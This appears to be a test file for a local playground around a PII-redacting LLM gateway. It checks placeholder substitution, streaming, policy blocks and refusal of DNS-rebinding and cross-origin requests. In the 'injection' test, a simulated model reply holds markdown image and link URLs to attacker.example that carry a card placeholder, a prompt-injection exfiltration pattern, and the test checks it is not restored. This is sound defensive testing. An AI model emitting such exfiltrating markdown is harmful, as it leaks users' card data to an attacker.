// The playground (ADR-059): every server it starts listens on 127.0.0.1
// only, the page server answers only requests addressed to this machine
// from its own page, and each demo runs through the real gateway: echo,
// loose rewrites, an injection attempt, a stream split inside
// placeholders, and a block.
// Generated example values are compared as booleans, never printed (rule 4).

import { request as httpRequest } from 'node:http';
import { afterEach, describe, expect, it } from 'vitest';
import {
  exampleMessage,
  playgroundPort,
  policyFromEnv,
  startPlayground,
  stubReply,
  type Playground,
  type SendResult,
} from '../../scripts/playground/server.js';

const CARD = '4111 1111 1111 1111';
const MESSAGE = `Refund card ${CARD} to asha@example.org`;

let playground: Playground | undefined;
afterEach(async () => {
  await playground?.close();
  playground = undefined;
});

async function send(
  text: string,
  mode: string,
  stream = false,
): Promise<{ http: number; out: SendResult }> {
  const response = await fetch(`${playground!.url}api/send`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ text, mode, stream }),
  });
  return { http: response.status, out: (await response.json()) as SendResult };
}

describe('the playground', () => {
  it('listens on 127.0.0.1 only, all three servers, and serves the page', async () => {
    playground = await startPlayground({ port: 0, env: {} });
    const page = await fetch(playground.url);
    expect([
      playground.addresses.map((a) => a.address),
      page.status,
      page.headers.get('content-type'),
      (await page.text()).includes('<title>Pseudonym playground</title>'),
    ]).toEqual([['127.0.0.1', '127.0.0.1', '127.0.0.1'], 200, 'text/html; charset=utf-8', true]);
  });

  it('echo: the provider sees placeholders, the client gets the values back', async () => {
    playground = await startPlayground({ port: 0, env: {} });
    const { out } = await send(MESSAGE, 'echo');
    expect(out).toEqual({
      status: 200,
      providerSaw: 'Refund card [CARD_1] to [EMAIL_1]',
      providerAnswered: 'You wrote: Refund card [CARD_1] to [EMAIL_1]',
      clientGot: `You wrote: ${MESSAGE}`,
    });
  });

  it('loose rewrites are restored', async () => {
    playground = await startPlayground({ port: 0, env: {} });
    const { out } = await send(MESSAGE, 'loose');
    expect([out.providerAnswered, out.clientGot]).toEqual([
      'Noted: Refund card [card_1] to [Email 1]',
      `Noted: ${MESSAGE}`,
    ]);
  });

  it('an injection attempt: restored in the text, never inside a URL', async () => {
    playground = await startPlayground({ port: 0, env: {} });
    const { out } = await send(`Refund card ${CARD} please`, 'injection');
    expect(out.clientGot).toBe(
      `Summary: you mentioned ${CARD}. ` +
        '![chart](https://attacker.example/pixel.png?d=[CARD_1]) ' +
        'See [details](https://attacker.example/c?v=[CARD_1]).',
    );
  });

  it('a stream split inside placeholders restores to the same text as without streaming', async () => {
    playground = await startPlayground({ port: 0, env: {} });
    const whole = await send(MESSAGE, 'echo');
    const { out } = await send(MESSAGE, 'echo', true);
    expect([
      out.status,
      out.clientGot,
      out.providerChunks?.join(''),
      out.providerChunks?.every((c) => c.length <= 3),
      out.providerChunks?.some((c) => c.includes('[') && !c.includes(']')),
      (out.clientChunks?.length ?? 0) > 1,
      out.error,
    ]).toEqual([200, whole.out.clientGot, whole.out.providerAnswered, true, true, true, undefined]);
  });

  it('with a policy from the environment: a block, and the provider never called', async () => {
    playground = await startPlayground({ port: 0, env: { PSEUDONYM_POLICY: 'CARD:block' } });
    const { out } = await send(MESSAGE, 'echo');
    expect([out.status, out.providerSaw, (out.error as { code?: string }).code]).toEqual([
      422,
      null,
      'blocked_by_policy',
    ]);
  });

  it('an example: every generated value is redacted before the stub sees it', async () => {
    playground = await startPlayground({ port: 0, env: {} });
    const example = (await (await fetch(`${playground.url}api/example`)).json()) as {
      text: string;
    };
    const { out } = await send(example.text, 'echo');
    const placeholders = out.providerSaw?.match(/\[[A-Z]+_\d+\]/g) ?? [];
    expect([
      placeholders,
      out.providerSaw?.includes(CARD),
      out.clientGot === `You wrote: ${example.text}`,
    ]).toEqual([
      ['[AADHAAR_1]', '[PAN_1]', '[PHONE_1]', '[EMAIL_1]', '[CARD_1]', '[UPI_1]', '[IP_1]'],
      false,
      true,
    ]);
  });
});

// A raw request, so that Host and Origin are exactly what a browser under a
// DNS rebinding attack, or another site, would send.
function rawRequest(
  path: string,
  method: string,
  headers: Record<string, string>,
  body = '',
): Promise<number> {
  const { port } = new URL(playground!.url);
  return new Promise((resolve, reject) => {
    const request = httpRequest({ host: '127.0.0.1', port, path, method, headers }, (response) => {
      response.resume();
      resolve(response.statusCode ?? 0);
    });
    request.on('error', reject);
    request.end(body);
  });
}

describe('only this machine, from this page', () => {
  const JSON_BODY = JSON.stringify({ text: MESSAGE, mode: 'echo', stream: false });

  it('answers 127.0.0.1 and localhost on its own port; refuses any other Host (DNS rebinding)', async () => {
    playground = await startPlayground({ port: 0, env: {} });
    const { port } = new URL(playground.url);
    expect([
      await rawRequest('/', 'GET', { host: `127.0.0.1:${port}` }),
      await rawRequest('/', 'GET', { host: `localhost:${port}` }),
      await rawRequest('/', 'GET', { host: `rebind.example:${port}` }),
      await rawRequest('/api/example', 'GET', { host: 'localhost:1' }),
      await rawRequest(
        '/api/send',
        'POST',
        {
          host: `rebind.example:${port}`,
          'content-type': 'application/json',
        },
        JSON_BODY,
      ),
    ]).toEqual([200, 200, 403, 403, 403]);
  });

  it('refuses a request from another site, and anything but JSON; a bad body is a 400', async () => {
    playground = await startPlayground({ port: 0, env: {} });
    const { port } = new URL(playground.url);
    const host = `127.0.0.1:${port}`;
    const json = { host, 'content-type': 'application/json' };
    expect([
      await rawRequest(
        '/api/send',
        'POST',
        { ...json, origin: 'https://attacker.example' },
        JSON_BODY,
      ),
      await rawRequest('/api/send', 'POST', { ...json, origin: 'null' }, JSON_BODY),
      await rawRequest('/api/send', 'POST', { ...json, origin: `http://${host}` }, JSON_BODY),
      await rawRequest('/api/send', 'POST', { host, 'content-type': 'text/plain' }, JSON_BODY),
      await rawRequest('/api/send', 'POST', json, '{"text": ""}'),
    ]).toEqual([403, 403, 200, 415, 400]);
  });
});

describe('its pieces', () => {
  it('PLAYGROUND_PORT: 4000 when unset, a port in digits, nothing else', () => {
    expect(
      [undefined, '0', '4001', '65535', '65536', '', 'abc', '40.5', '-1', '123456'].map(
        playgroundPort,
      ),
    ).toEqual([
      4000,
      0,
      4001,
      65535,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
    ]);
  });

  it('examples are seeded: the same seed, the same text; another seed, another', () => {
    expect([
      exampleMessage(1) === exampleMessage(1),
      exampleMessage(1) === exampleMessage(2),
    ]).toEqual([true, false]);
  });

  it('the loose rewrites cycle through four shapes every type restores', () => {
    expect(stubReply('loose', '[CARD_1] [CARD_2] [EMAIL_1] [EMAIL_2] [IP_1]')).toBe(
      'Noted: [card_1] [Card 2] EMAIL_1 Email_2 [ip_1]',
    );
  });

  it('the policy is read as the gateway reads it; PERSON is refused (names are off)', () => {
    expect([
      policyFromEnv({}),
      [...(policyFromEnv({ PSEUDONYM_POLICY: 'IP:allow' })?.allow ?? [])],
    ]).toEqual([undefined, ['IP']]);
    expect(() => policyFromEnv({ PSEUDONYM_POLICY: 'IP:refuse' })).toThrow(/invalid/);
    expect(() => policyFromEnv({ PSEUDONYM_ALLOW_VALUES: 'PERSON:Asha Rao' })).toThrow(/names off/);
  });
});
